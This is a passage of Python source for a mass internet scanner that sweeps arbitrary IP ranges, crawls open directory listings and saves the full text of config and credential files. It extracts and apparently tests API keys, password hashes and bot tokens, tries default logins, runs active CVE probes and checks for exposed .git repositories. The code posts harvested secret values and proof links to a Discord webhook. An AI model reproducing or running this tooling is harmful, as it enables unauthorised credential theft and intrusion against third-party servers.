                                print(f"                [{secret['severity']}] {secret['type']}: {secret['value'][:50]}...")

                            # Auto-ingest API keys and test them
                            auto_ingest_api_keys(secrets, file_info['url'])

                            # Auto-ingest password hashes
                            auto_ingest_password_hashes(secrets, file_info['url'])

                            # Auto-ingest Telegram bot tokens
                            auto_ingest_telegram_tokens(secrets, file_info['url'])

                    # Save full raw content of config / credential files to DB
                    if category in ['config', 'credentials', 'backup']:
                        try:
                            raw_resp = requests.get(
                                file_info['url'], timeout=10, verify=False,
                                headers={'User-Agent': 'Mozilla/5.0'}
                            )
                            if raw_resp.status_code == 200:
                                from urllib.parse import urlparse
                                host = urlparse(file_info['url']).netloc
                                db.save_config_file(
                                    url=file_info['url'],
                                    filename=file_info['name'],
                                    category=category,
                                    source_host=host,
                                    content=raw_resp.text,
                                    secrets=finding.get('secrets'),
                                )
                                print(f"[CONFIG] Saved full content of {file_info['name']} ({len(raw_resp.content)} bytes)")
                        except Exception as _ce:
                            print(f"[CONFIG] Could not save content of {file_info['url']}: {_ce}")

                    local_findings.append(finding)
                    self.findings.append(finding)

                if file_info['is_directory'] and depth < self.max_depth:
                    sub_findings = self.crawl_directory(file_info['url'], depth + 1)
                    local_findings.extend(sub_findings)
            
        except Exception as e:
            print(f"[ERROR] Crawling {url}: {e}")
        
        return local_findings

def take_screenshot(url: str):
    """Take a screenshot of a URL. Returns (base64_string, filepath) or (None, None)."""
    try:
        from playwright.sync_api import sync_playwright

        with sync_playwright() as p:
            browser = p.chromium.launch(
                headless=True,
                args=['--no-sandbox', '--disable-dev-shm-usage', '--ignore-certificate-errors']
            )
            context = browser.new_context(ignore_https_errors=True)
            page = context.new_page(viewport={'width': 1280, 'height': 720})

            try:
                page.goto(url, timeout=30000, wait_until='domcontentloaded')
                screenshot_bytes = page.screenshot(full_page=True)
            except Exception as e:
                print(f"[ERROR] Screenshot navigation failed for {url}: {e}")
                browser.close()
                return None, None

            browser.close()

            timestamp = int(time.time())
            screenshots_dir = Path("/app/screenshots")
            screenshots_dir.mkdir(exist_ok=True)

            filename = f"{timestamp}_{urlparse(url).netloc.replace(':', '_')}.png"
            filepath = screenshots_dir / filename

            with open(filepath, 'wb') as f:
                f.write(screenshot_bytes)

            print(f"[SCREENSHOT] Saved: {filepath}")
            return base64.b64encode(screenshot_bytes).decode('utf-8'), str(filepath)
    except Exception as e:
        print(f"[ERROR] Screenshot failed for {url}: {e}")
        return None, None

def send_discord_vuln_alert(url: str, server: str,
                            confirmed: List[Dict[str, Any]],
                            all_probes: List[Dict[str, Any]]):
    """Fires immediately when active probes confirm a vulnerability – no directory listing required."""
    if not DISCORD_WEBHOOK_URL:
        return

    severities = [f['severity'] for f in confirmed]
    top_severity = 'CRITICAL' if 'CRITICAL' in severities else 'HIGH'
    color = 0xFF0000 if top_severity == 'CRITICAL' else 0xFF6600

    confirmed_lines = []
    for f in confirmed:
        line = f"✅ **[{f['severity']}]** `{f['cve']}` – {f['description']}"
        if f.get('probe_url'):
            line += f"\n   └ [Proof URL]({f['probe_url']})"
        confirmed_lines.append(line)

    likely = [f for f in all_probes if not f.get('confirmed')]
    likely_text = "\n".join(
        f"⚠️ `{f['cve']}` – {f['description']}" for f in likely[:5]
    ) if likely else None

    embed = {
        "title": f"🚨 CONFIRMED VULNERABILITY – {top_severity}",
        "description": f"**Target:** {url}\n**Server:** {server}",
        "color": color,
        "timestamp": datetime.utcnow().isoformat(),
        "fields": [
            {
                "name": f"✅ Confirmed ({len(confirmed)})",
                "value": "\n".join(confirmed_lines)[:1024],
                "inline": False,
            }
        ]
    }
    if likely_text:
        embed["fields"].append({
            "name": f"⚠️ Also Detected (fingerprint only, {len(likely)})",
            "value": likely_text[:512],
            "inline": False,
        })

    try:
        requests.post(DISCORD_WEBHOOK_URL,
                      json={"username": "Deep Web Scanner", "embeds": [embed]},
                      timeout=10)
        print(f"[DISCORD] Vuln alert sent for {url}")
    except Exception as e:
        print(f"[ERROR] Discord vuln alert failed: {e}")


def send_discord_notification(findings: List[Dict[str, Any]], url: str,
                              vulnerabilities: List[Dict[str, str]] = None,
                              active_probe_findings: List[Dict[str, Any]] = None,
                              screenshot_path: str = None):
    if not DISCORD_WEBHOOK_URL:
        print("[INFO] Discord webhook not configured")
        return

    embed = {
        "title": "ALERT: Open Directory with Sensitive Files Found!",
        "description": f"**URL:** {url}\n**Files Found:** {len(findings)}",
        "color": 16711680,
        "timestamp": datetime.utcnow().isoformat(),
        "fields": []
    }

    if vulnerabilities:
        vuln_text = "\n".join([f"**[{v['severity']}]** {v['cve']}: {v['description']}" for v in vulnerabilities])
        embed["fields"].append({
            "name": "VULNERABILITIES DETECTED (version-based)",
            "value": vuln_text[:1024],
            "inline": False
        })

    if active_probe_findings:
        confirmed = [f for f in active_probe_findings if f.get('confirmed')]
        likely = [f for f in active_probe_findings if not f.get('confirmed')]
        probe_lines = []
        for f in confirmed:
            probe_lines.append(f"✅ **[{f['severity']}]** {f['cve']}: {f['description']}")
        for f in likely[:5]:
            probe_lines.append(f"⚠️ **[{f['severity']}]** {f['cve']}: {f['description']}")
        if probe_lines:
            embed["fields"].append({
                "name": f"ACTIVE PROBE FINDINGS ({len(active_probe_findings)})",
                "value": "\n".join(probe_lines)[:1024],
                "inline": False
            })

    # Collect API keys/secrets from findings
    all_secrets = []
    for finding in findings:
        if finding.get('has_secrets') and finding.get('secrets'):
            secrets_data = finding.get('secrets', {})
            if isinstance(secrets_data, dict) and secrets_data.get('findings'):
                for secret in secrets_data['findings']:
                    # Get the source URL from the secret itself, or fall back to the file URL
                    secret_url = secret.get('source_url') or finding.get('url') or secrets_data.get('url', '')
                    all_secrets.append({
                        'type': secret.get('type', 'unknown'),
                        'value': secret.get('value', '')[:40] + '...' if len(secret.get('value', '')) > 40 else secret.get('value', ''),
                        'severity': secret.get('severity', 'HIGH'),
                        'file': finding.get('filename', 'unknown'),
                        'url': secret_url
                    })

    # Add API keys/secrets field if any found
    if all_secrets:
        # Group by severity
        critical_secrets = [s for s in all_secrets if s['severity'] == 'CRITICAL']
        high_secrets = [s for s in all_secrets if s['severity'] == 'HIGH']

        secrets_text = ""
        if critical_secrets:
            secrets_text += "**CRITICAL:**\n"
            for s in critical_secrets[:5]:
                # Include clickable URL if available
                if s.get('url'):
                    secrets_text += f"* `{s['type']}`: `{s['value']}` ([{s['file']}]({s['url']}))\n"
                else:
                    secrets_text += f"* `{s['type']}`: `{s['value']}` (in {s['file']})\n"
            if len(critical_secrets) > 5:
                secrets_text += f"... and {len(critical_secrets) - 5} more critical\n"

        if high_secrets:
            secrets_text += "\n**HIGH:**\n"
            for s in high_secrets[:5]:
                # Include clickable URL if available
                if s.get('url'):
                    secrets_text += f"* `{s['type']}`: `{s['value']}` ([{s['file']}]({s['url']}))\n"
                else:
                    secrets_text += f"* `{s['type']}`: `{s['value']}` (in {s['file']})\n"
            if len(high_secrets) > 5:
                secrets_text += f"... and {len(high_secrets) - 5} more high severity\n"

        if secrets_text:
            embed["fields"].append({
                "name": f"API KEYS & SECRETS FOUND ({len(all_secrets)})",
                "value": secrets_text[:1024],  # Discord field limit
                "inline": False
            })

    by_category = {}
    for finding in findings[:20]:
        cat = finding['category']
        if cat not in by_category:
            by_category[cat] = []
        by_category[cat].append(finding)

    for category, items in by_category.items():
        field_value = "\n".join([f"* [{f['filename']}]({f['url']})" for f in items[:5]])
        if len(items) > 5:
            field_value += f"\n... and {len(items) - 5} more"

        embed["fields"].append({
            "name": f">> {category.upper()} ({len(items)})",
            "value": field_value,
            "inline": False
        })

    payload = {"username": "Deep Web Scanner", "embeds": [embed]}

    try:
        if screenshot_path and os.path.exists(screenshot_path):
            embed["image"] = {"url": "attachment://screenshot.png"}
            import io
            with open(screenshot_path, 'rb') as f:
                files = {"file": ("screenshot.png", f, "image/png")}
                response = requests.post(
                    DISCORD_WEBHOOK_URL,
                    data={"payload_json": json.dumps(payload)},
                    files=files
                )
        else:
            response = requests.post(DISCORD_WEBHOOK_URL, json=payload)
        response.raise_for_status()
        print(f"[DISCORD] Notification sent for {url}" + (" with screenshot" if screenshot_path else ""))
    except Exception as e:
        print(f"[ERROR] Discord notification failed: {e}")

class DeepWebScanner:
    def __init__(self, ports=None, callback=None, test_credentials=False):
        self.results = []
        self.stats = {
            'total_scanned': 0,
            'webservers_found': 0,
            'directory_listings': 0,
            'interesting_findings': 0,
            'current_ip_range': None,
            'current_ip': None
        }
        self.ports = ports or [80, 443, 3000, 3128, 5000, 8080, 8081, 8443, 4434]
        self.callback = callback
        self.test_credentials = test_credentials
        self.running = False
        
    def check_port(self, ip: str, port: int) -> bool:
        try:
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
                sock.settimeout(1)
                result = sock.connect_ex((ip, port))
                return result == 0
        except:
            return False
    
    def check_website(self, ip: str, port: int) -> Optional[Dict[str, Any]]:
        try:
            protocol = 'https' if port in [443, 8443, 4434] else 'http'
            url = f"{protocol}://{ip}" if port in [80, 443] else f"{protocol}://{ip}:{port}"
            
            session = requests.Session()
            session.headers['User-Agent'] = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
            
            head = session.head(url, timeout=10, verify=False, allow_redirects=True)
            content_type = head.headers.get('content-type', '').lower()
            
            allowed_types = ['html', 'text', 'plain', 'xml']
            if not any(ct in content_type for ct in allowed_types):
                return None
            
            response = session.get(url, timeout=15, verify=False, allow_redirects=True)
            
            if response.status_code in [400, 401, 403, 404, 500, 502, 503, 504]:
                return None
            
            soup = BeautifulSoup(response.text, 'html.parser')
            
            title = soup.find('title')
            title_text = title.get_text().strip() if title else 'No title'
            
            default_titles = [
                'apache2 ubuntu default page',
                'apache http server test page',
                'test page for the apache http server',
                'nginx default page',
                'welcome to nginx',
                'apache2 debian default page',
                'iis windows server',
                'it works!',
                'default web site page',
                'under construction',
                'coming soon',
                'default page'
            ]
            
            title_lower = title_text.lower()
            
            crawler = DirectoryCrawler(url)
            is_dir_listing = crawler.is_directory_listing(response, soup)
            
            is_default_page = any(default in title_lower for default in default_titles)
            if is_default_page and not is_dir_listing:
                return None
            
            text_lower = response.text.lower()
            default_content_indicators = [
                'it works!',
                'apache2 ubuntu default page',
                'this is the default web page for this server',
                'the web server is running but no content',
                'if you can see this page, the web server',
                'placeholder page'
            ]
            
            if len(response.content) < 2000:
                if any(indicator in text_lower for indicator in default_content_indicators):
                    return None
            
            server = response.headers.get('Server', 'Unknown')

            vulns = check_vulnerabilities(server)

            # Active CVE probes (product fingerprinting + targeted requests)
            active_findings = run_active_probes(
                url,
                server_header=server,
                page_title=title_text,
                page_body=response.text[:4000],
            )
            if active_findings:
                print(f"[PROBE] {url} - {len(active_findings)} active probe finding(s)")
                for af in active_findings:
                    status = 'CONFIRMED' if af.get('confirmed') else 'LIKELY'
                    print(f"        [{af['severity']}][{status}] {af['cve']}: {af['description']}")
                confirmed_findings = [f for f in active_findings if f.get('confirmed')]
                if confirmed_findings:
                    send_discord_vuln_alert(url, server, confirmed_findings, active_findings)

            has_login = len(soup.find_all(attrs={'type': 'password'})) > 0

            # Determine category based on findings
            category = 'website'  # default category
            if is_dir_listing:
                category = 'directory_listing'
            elif has_login:
                category = 'login_page'
            elif vulns or active_findings:
                category = 'vulnerable_service'

            result = {
                'url': url,
                'ip': ip,
                'port': port,
                'title': title_text,
                'server': server,
                'content_size': len(response.content),
                'has_login': has_login,
                'timestamp': datetime.now().isoformat(),
                'is_directory_listing': False,
                'status_code': response.status_code,
                'vulnerabilities': vulns,
                'active_probe_findings': active_findings,
                'category': category
            }

            if vulns:
                print(f"[VULN] {url} - {server}")
                for v in vulns:
                    print(f"       [{v['severity']}] {v['cve']}: {v['description']}")

            # Check for exposed .git directory (CRITICAL vulnerability)
            git_exposure = check_git_exposure(url)
            if git_exposure and git_exposure.get('exposed'):
                result['git_exposure'] = git_exposure
                result['has_git_exposure'] = True
                category = 'git_exposure'  # Override category for critical finding

                # Add git secrets to findings
                if git_exposure.get('potential_secrets'):
                    if 'secrets' not in result:
                        result['secrets'] = {'total_secrets': 0, 'findings': []}
                        result['has_secrets'] = True
                    result['secrets']['findings'].extend(git_exposure['potential_secrets'])
                    result['secrets']['total_secrets'] += len(git_exposure['potential_secrets'])

            # Test default credentials if login form is present AND testing is enabled
            if has_login and self.test_credentials:
                print(f"[LOGIN] Testing default credentials on {url}...")
                cred_result = test_default_credentials(url, soup)
                if cred_result:
                    result['default_credentials'] = cred_result
                    print(f"[CREDS FOUND] {url} - {cred_result['username']}:{cred_result['password']} ({cred_result['credential_type']})")
                    if cred_result.get('redirect_location'):
                        print(f"              Redirects to: {cred_result['redirect_location']}")
            elif has_login and not self.test_credentials:
                print(f"[LOGIN] Login form found at {url} (credential testing disabled)")
            
            if is_dir_listing:
                result['is_directory_listing'] = True
                print(f"[DIRECTORY] Found at {url}, checking if empty...")

                # Check if directory has any files
                try:
                    response_check = session.get(url, timeout=10, verify=False, allow_redirects=True)
                    soup_check = BeautifulSoup(response_check.text, 'html.parser')
                    files = crawler.extract_files_from_listing(soup_check, url)

                    # Filter out parent directory links
                    actual_files = [f for f in files if not f['name'].startswith('..') and f['name'] not in ['Parent Directory', 'Up']]

                    # Ignore completely empty directory listings
                    if len(actual_files) == 0:
                        print(f"[DIRECTORY] Empty directory listing at {url}, ignoring...")
                        return None
                except:
                    pass  # Continue if we can't check

                print(f"[DIRECTORY] Crawling {url}...")
                findings = crawler.crawl_directory(url)

                if findings:
                    result['findings'] = findings
                    result['findings_count'] = len(findings)

                    # Aggregate secrets from all findings
                    all_secrets = []
                    for finding in findings:
                        if finding.get('has_secrets') and finding.get('secrets'):
                            all_secrets.extend(finding['secrets']['findings'])

                    if all_secrets:
                        result['has_secrets'] = True
                        result['secrets'] = {
                            'total_secrets': len(all_secrets),
                            'findings': all_secrets
                        }

                    self.stats['interesting_findings'] += len(findings)
                else:
                    result['findings'] = []
                    result['findings_count'] = 0

                # Take screenshot for directory listings
                print(f"[SCREENSHOT] Taking screenshot of {url}...")
                screenshot_b64, screenshot_path = take_screenshot(url)
                if screenshot_b64:
                    result['screenshot'] = screenshot_b64
                    print(f"[SCREENSHOT] Successfully captured and saved: {screenshot_path}")
                else:
                    screenshot_path = None
                    print(f"[SCREENSHOT] Failed to capture screenshot")

                # Send Discord notification with screenshot
                if findings:
                    send_discord_notification(findings, url, vulns,
                                              active_probe_findings=active_findings,
                                              screenshot_path=screenshot_path)

                self.stats['directory_listings'] += 1

            has_vulns = len(vulns) > 0
            has_active_findings = len(active_findings) > 0
            has_login = result['has_login']
            has_git = result.get('has_git_exposure', False)
            is_interesting = has_vulns or has_active_findings or has_login or is_dir_listing or has_git

            if not is_interesting:
                return None
            
            self.stats['webservers_found'] += 1
            return result
            
        except Exception as e:
            return None
    
    def scan_ip_range(self, ip_range: str, max_workers: int = 100):
        if not self.running:
            return

        print(f"[SCAN] Starting scan of {ip_range}")

        # Update current IP range being scanned
        self.stats['current_ip_range'] = ip_range
        if self.callback:
            self.callback({'type': 'stats', 'data': self.stats})

        if '-' in ip_range:
            start_ip, end_ip = ip_range.split('-')
            start = ipaddress.IPv4Address(start_ip.strip())
            end = ipaddress.IPv4Address(end_ip.strip())
            
            current = start
            ips_to_scan = []
            while current <= end:
                ips_to_scan.append(str(current))
                current += 1
        elif '/' in ip_range:
            network = ipaddress.ip_network(ip_range.strip())
            ips_to_scan = [str(ip) for ip in network.hosts()]
        else:
            ips_to_scan = [ip_range.strip()]
        
        total_checks = len(ips_to_scan) * len(self.ports)
        print(f"[INFO] Scanning {len(ips_to_scan)} IPs across {len(self.ports)} ports ({total_checks} total checks)")
        
        scan_targets = []
        for ip in ips_to_scan:
            for port in self.ports:
                scan_targets.append((ip, port))
        
        def scan_target(target):
            ip, port = target
            if not self.running:
                return None

            self.stats['total_scanned'] += 1
            self.stats['current_ip'] = ip

            # Send updates less frequently: first 100 checks, then every 100 checks
            if self.stats['total_scanned'] <= 100 or self.stats['total_scanned'] % 100 == 0:
                if self.callback:
                    self.callback({'type': 'stats', 'data': self.stats})
            
            if self.check_port(ip, port):
                result = self.check_website(ip, port)
                if result:
                    self.results.append(result)
                    print(f"[FOUND] {result['url']} - {result['title']}")

                    if result.get('is_directory_listing'):
                        print(f"        Directory listing with {result.get('findings_count', 0)} interesting files")

                    # Save finding to database
                    db.save_finding(result)

                    if self.callback:
                        self.callback({'type': 'result', 'data': result})

                    return result
            return None
        
        with ThreadPoolExecutor(max_workers=max_workers) as executor:
            executor.map(scan_target, scan_targets)
        
        if self.callback:
            self.callback({'type': 'stats', 'data': self.stats})
        
        return self.stats
    
    def scan_from_file(self, input_file: str, max_workers: int = 100):
        print(f"[FILE] Reading IP ranges from {input_file}")

        try:
            with open(input_file, 'r') as f:
                lines = f.readlines()

            valid_lines = [l.strip() for l in lines if l.strip() and not l.strip().startswith('#')]

            # Randomize the order of IP ranges
            random.shuffle(valid_lines)
            print(f"[INFO] Found {len(valid_lines)} IP ranges to scan (randomized order)")

            for idx, line in enumerate(valid_lines, 1):
                if not self.running:
                    break
                print(f"\n[{idx}/{len(valid_lines)}] Processing range: {line}")
                self.scan_ip_range(line, max_workers)
            
            print(f"\n[COMPLETE] Scan finished!")
            print(f"  Total checked: {self.stats['total_scanned']}")
            print(f"  Webservers: {self.stats['webservers_found']}")
            print(f"  Open directories: {self.stats['directory_listings']}")
            print(f"  Sensitive files: {self.stats['interesting_findings']}")
            
            Path("results").mkdir(exist_ok=True)
            timestamp = int(time.time())
            result_file = f'results/scan_{timestamp}.json'
            with open(result_file, 'w') as f:
                json.dump({
                    'stats': self.stats,
                    'results': self.results,
                    'timestamp': datetime.now().isoformat()
                }, f, indent=2)
            
            print(f"\n[SAVED] Results saved to {result_file}")
            
        except FileNotFoundError:
            print(f"[ERROR] Input file not found: {input_file}")
        except Exception as e:
            print(f"[ERROR] Error reading file: {e}")
    
    def stop(self):
        self.running = False
        print("[STOP] Scan stopped")


# ============================================================================
# ASYNC SCANNER - High-performance async scanning using aiohttp
# ============================================================================

class AsyncDeepWebScanner:
    """
    High-performance async scanner using aiohttp for concurrent HTTP requests.
    This can scan 5-10x faster than the synchronous version.
    """

    def __init__(self, ports=None, callback=None, test_credentials=False, max_concurrent=200):
        self.results = []
        self.stats = {
            'total_scanned': 0,
            'webservers_found': 0,
            'directory_listings': 0,
            'interesting_findings': 0,
            'git_exposures': 0,
            'current_ip_range': None,
            'current_ip': None
        }
        self.ports = ports or [80, 443, 3000, 3128, 5000, 8080, 8081, 8443, 4434]
        self.callback = callback
        self.test_credentials = test_credentials
        self.max_concurrent = max_concurrent
        self.running = False
        self.semaphore = None

    async def check_port_async(self, ip: str, port: int) -> bool:
        """Async port check using asyncio"""
        try:
            future = asyncio.open_connection(ip, port)
            reader, writer = await asyncio.wait_for(future, timeout=1.0)
            writer.close()
            await writer.wait_closed()
            return True
        except:
            return False

    async def check_website_async(self, session: aiohttp.ClientSession, ip: str, port: int) -> Optional[Dict[str, Any]]:
        """Async version of website checking"""
        try:
            protocol = 'https' if port in [443, 8443, 4434] else 'http'
            url = f"{protocol}://{ip}" if port in [80, 443] else f"{protocol}://{ip}:{port}"

            timeout = aiohttp.ClientTimeout(total=15)

            # HEAD request first to check content type
            try:
                async with session.head(url, timeout=timeout, allow_redirects=True, ssl=False) as head_response:
                    content_type = head_response.headers.get('content-type', '').lower()
                    allowed_types = ['html', 'text', 'plain', 'xml']
                    if not any(ct in content_type for ct in allowed_types):
                        return None
            except:
                pass  # Proceed with GET if HEAD fails

            # GET request
            async with session.get(url, timeout=timeout, allow_redirects=True, ssl=False) as response:
                if response.status in [400, 401, 403, 404, 500, 502, 503, 504]:
                    return None

                content = await response.text()
                soup = BeautifulSoup(content, 'html.parser')

                title = soup.find('title')
                title_text = title.get_text().strip() if title else 'No title'

                # Skip default pages
                default_titles = [
                    'apache2 ubuntu default page', 'apache http server test page',
                    'nginx default page', 'welcome to nginx', 'it works!',
                    'default web site page', 'under construction', 'coming soon'
                ]

                title_lower = title_text.lower()
                if any(default in title_lower for default in default_titles):
                    # Still check for git exposure on default pages
                    pass

                server = response.headers.get('Server', 'Unknown')
                vulns = check_vulnerabilities(server)

                # Active CVE probes (run in thread pool to avoid blocking async loop)
                loop = asyncio.get_event_loop()
                active_findings = await loop.run_in_executor(
                    None, run_active_probes, url, server, title_text, content[:4000]
                )
                if active_findings:
                    print(f"[PROBE] {url} - {len(active_findings)} active probe finding(s)")
                    confirmed_findings = [f for f in active_findings if f.get('confirmed')]
                    if confirmed_findings:
                        send_discord_vuln_alert(url, server, confirmed_findings, active_findings)

                has_login = len(soup.find_all(attrs={'type': 'password'})) > 0

                # Check for directory listing
                text_lower = content.lower()
                is_dir_listing = any([
                    'index of /' in text_lower,
                    'directory listing' in text_lower,
                    'parent directory' in text_lower,
                    title_lower.startswith('index of')
                ])

                # Determine category
                category = 'website'
                if is_dir_listing:
                    category = 'directory_listing'
                elif has_login:
                    category = 'login_page'
                elif vulns or active_findings:
                    category = 'vulnerable_service'

                result = {
                    'url': url,
                    'ip': ip,
                    'port': port,
                    'title': title_text,
                    'server': server,
                    'content_size': len(content),
                    'has_login': has_login,
                    'timestamp': datetime.now().isoformat(),
                    'is_directory_listing': is_dir_listing,
                    'status_code': response.status,
                    'vulnerabilities': vulns,
                    'active_probe_findings': active_findings,
                    'category': category
                }

                # Async git exposure check
                git_exposure = await async_check_git_exposure(session, url)
                if git_exposure and git_exposure.get('exposed'):
                    result['git_exposure'] = git_exposure
                    result['has_git_exposure'] = True
                    result['category'] = 'git_exposure'
                    self.stats['git_exposures'] += 1

                    if git_exposure.get('potential_secrets'):
                        result['secrets'] = {
                            'total_secrets': len(git_exposure['potential_secrets']),
                            'findings': git_exposure['potential_secrets']
                        }
                        result['has_secrets'] = True

                # If directory listing, crawl it for interesting files
                if is_dir_listing:
                    print(f"[DIRECTORY] Found at {url}, crawling...")
                    crawler = DirectoryCrawler(url)
                    findings = crawler.crawl_directory(url)

                    if findings:
                        result['findings'] = findings
                        result['findings_count'] = len(findings)

                        # Aggregate secrets from all findings
                        all_secrets = []
                        for finding in findings:
                            if finding.get('has_secrets') and finding.get('secrets'):
                                all_secrets.extend(finding['secrets']['findings'])

                        if all_secrets:
                            result['has_secrets'] = True
                            result['secrets'] = {
                                'total_secrets': len(all_secrets),
                                'findings': all_secrets
                            }

                        self.stats['interesting_findings'] += len(findings)
                    else:
                        result['findings'] = []
                        result['findings_count'] = 0

                    # Take screenshot in thread (Playwright is sync)
                    screenshot_path = None
                    try:
                        loop = asyncio.get_event_loop()
                        screenshot_b64, screenshot_path = await loop.run_in_executor(None, take_screenshot, url)
                        if screenshot_b64:
                            result['screenshot'] = screenshot_b64
                            print(f"[SCREENSHOT] Saved: {screenshot_path}")
                        else:
                            print(f"[SCREENSHOT] Failed for {url}")
                    except Exception as e:
                        print(f"[SCREENSHOT] Error for {url}: {e}")

                    # Send Discord notification with screenshot
                    if findings:
                        send_discord_notification(findings, url, vulns,
                                                  active_probe_findings=active_findings,
                                                  screenshot_path=screenshot_path)

                # Determine if interesting
                has_vulns = len(vulns) > 0
                has_active_findings = len(active_findings) > 0
                has_git = result.get('has_git_exposure', False)
                has_findings = result.get('findings_count', 0) > 0
                is_interesting = has_vulns or has_active_findings or has_login or is_dir_listing or has_git or has_findings

                if not is_interesting:
                    return None

                return result

        except asyncio.TimeoutError:
            return None
        except aiohttp.ClientError as e:
            # Network errors are common, log only if verbose
            return None
        except Exception as e:
            # Log unexpected errors
            db.log_error('SCANNER', f'Unexpected error checking {ip}:{port}', str(e), error_type=type(e).__name__)
            return None

    async def scan_target(self, session: aiohttp.ClientSession, ip: str, port: int):
        """Scan a single IP:port target"""
        async with self.semaphore:
            if not self.running:
                return None

            self.stats['total_scanned'] += 1
            self.stats['current_ip'] = ip

            # Report progress periodically
            if self.stats['total_scanned'] <= 100 or self.stats['total_scanned'] % 100 == 0:
                if self.callback:
                    self.callback({'type': 'stats', 'data': self.stats})

            # Check if port is open
            if await self.check_port_async(ip, port):
                result = await self.check_website_async(session, ip, port)
                if result:
                    self.results.append(result)
                    self.stats['webservers_found'] += 1

                    if result.get('is_directory_listing'):
                        self.stats['directory_listings'] += 1

                    print(f"[FOUND] {result['url']} - {result['title']}")

                    if result.get('has_git_exposure'):
                        print(f"        [CRITICAL] Git repository exposed!")

                    # Save to database
                    db.save_finding(result)

                    if self.callback:
                        self.callback({'type': 'result', 'data': result})

                    return result

            return None

    async def scan_ip_range_async(self, ip_range: str):
        """Async scan of an IP range"""
        if not self.running:
            return

        print(f"[ASYNC SCAN] Starting scan of {ip_range}")
        self.stats['current_ip_range'] = ip_range

        # Parse IP range
        ips_to_scan = []
        if '-' in ip_range:
            start_ip, end_ip = ip_range.split('-')
            start = ipaddress.IPv4Address(start_ip.strip())
            end = ipaddress.IPv4Address(end_ip.strip())
            current = start
            while current <= end:
                ips_to_scan.append(str(current))
                current += 1
        elif '/' in ip_range:
            network = ipaddress.ip_network(ip_range.strip())
            ips_to_scan = [str(ip) for ip in network.hosts()]
        else:
            ips_to_scan = [ip_range.strip()]

        # Build target list
        targets = [(ip, port) for ip in ips_to_scan for port in self.ports]
        random.shuffle(targets)

        total_checks = len(targets)
        print(f"[INFO] Scanning {len(ips_to_scan)} IPs across {len(self.ports)} ports ({total_checks} total checks)")

        # Create semaphore for concurrency control
        self.semaphore = asyncio.Semaphore(self.max_concurrent)

        # Create SSL context that ignores certificate errors
        ssl_context = ssl.create_default_context()
        ssl_context.check_hostname = False
        ssl_context.verify_mode = ssl.CERT_NONE

        # Create aiohttp session with connection pooling
        connector = aiohttp.TCPConnector(
            limit=self.max_concurrent,
            limit_per_host=10,
            ssl=ssl_context
        )

        try:
            async with aiohttp.ClientSession(
                connector=connector,
                headers={'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'}
            ) as session:
                # Create tasks for all targets
                tasks = [self.scan_target(session, ip, port) for ip, port in targets]

                # Run with progress and capture exceptions
                results = await asyncio.gather(*tasks, return_exceptions=True)

                # Log any exceptions that occurred
                exception_count = 0
                for result in results:
                    if isinstance(result, Exception):
                        exception_count += 1
                        if exception_count <= 5:  # Only log first 5 to avoid spam
                            db.log_error('SCANNER', f'Task exception in range {ip_range}',
                                        str(result), ip_range=ip_range, error_type=type(result).__name__)

                if exception_count > 5:
                    db.log_warning('SCANNER', f'Suppressed {exception_count - 5} additional exceptions',
                                  ip_range=ip_range)

        except Exception as e:
            db.log_error('SCANNER', f'Fatal error scanning range {ip_range}',
                        str(e), ip_range=ip_range, error_type=type(e).__name__)

        if self.callback:
            self.callback({'type': 'stats', 'data': self.stats})

    def scan_ip_range(self, ip_range: str, max_workers: int = 200):
        """Synchronous wrapper for async scanning"""
        self.max_concurrent = max_workers
        asyncio.run(self.scan_ip_range_async(ip_range))

    def scan_from_file(self, input_file: str, max_workers: int = 200):
        """Scan IP ranges from a file using async scanning"""
        print(f"[FILE] Reading IP ranges from {input_file}")
        self.running = True
        self.max_concurrent = max_workers

        try:
            with open(input_file, 'r') as f:
                lines = f.readlines()

            valid_lines = [l.strip() for l in lines if l.strip() and not l.strip().startswith('#')]
            random.shuffle(valid_lines)
            print(f"[INFO] Found {len(valid_lines)} IP ranges to scan (randomized order)")

            for idx, line in enumerate(valid_lines, 1):
                if not self.running:
                    break
                print(f"\n[{idx}/{len(valid_lines)}] Processing range: {line}")
                self.scan_ip_range(line, max_workers)

            print(f"\n[COMPLETE] Async scan finished!")
            print(f"  Total checked: {self.stats['total_scanned']}")
            print(f"  Webservers: {self.stats['webservers_found']}")
            print(f"  Open directories: {self.stats['directory_listings']}")
            print(f"  Git exposures: {self.stats['git_exposures']}")
            print(f"  Sensitive files: {self.stats['interesting_findings']}")

            Path("results").mkdir(exist_ok=True)
            timestamp = int(time.time())
            result_file = f'results/async_scan_{timestamp}.json'
            with open(result_file, 'w') as f:
                json.dump({
                    'stats': self.stats,
                    'results': self.results,
                    'timestamp': datetime.now().isoformat()
                }, f, indent=2)

            print(f"\n[SAVED] Results saved to {result_file}")
            db.log_info('SCANNER', f'Scan completed: {self.stats["total_scanned"]} checked, {self.stats["webservers_found"]} found')

        except FileNotFoundError:
            error_msg = f"Input file not found: {input_file}"
            print(f"[ERROR] {error_msg}")
            db.log_error('SCANNER', error_msg, error_type='FileNotFoundError')
        except Exception as e:
            error_msg = f"Error during scan: {str(e)}"
            print(f"[ERROR] {error_msg}")
            db.log_error('SCANNER', error_msg, str(e), error_type=type(e).__name__)

    def stop(self):
        self.running = False
        print("[STOP] Async scan stopped")
        db.log_info('SCANNER', 'Scan stopped by user')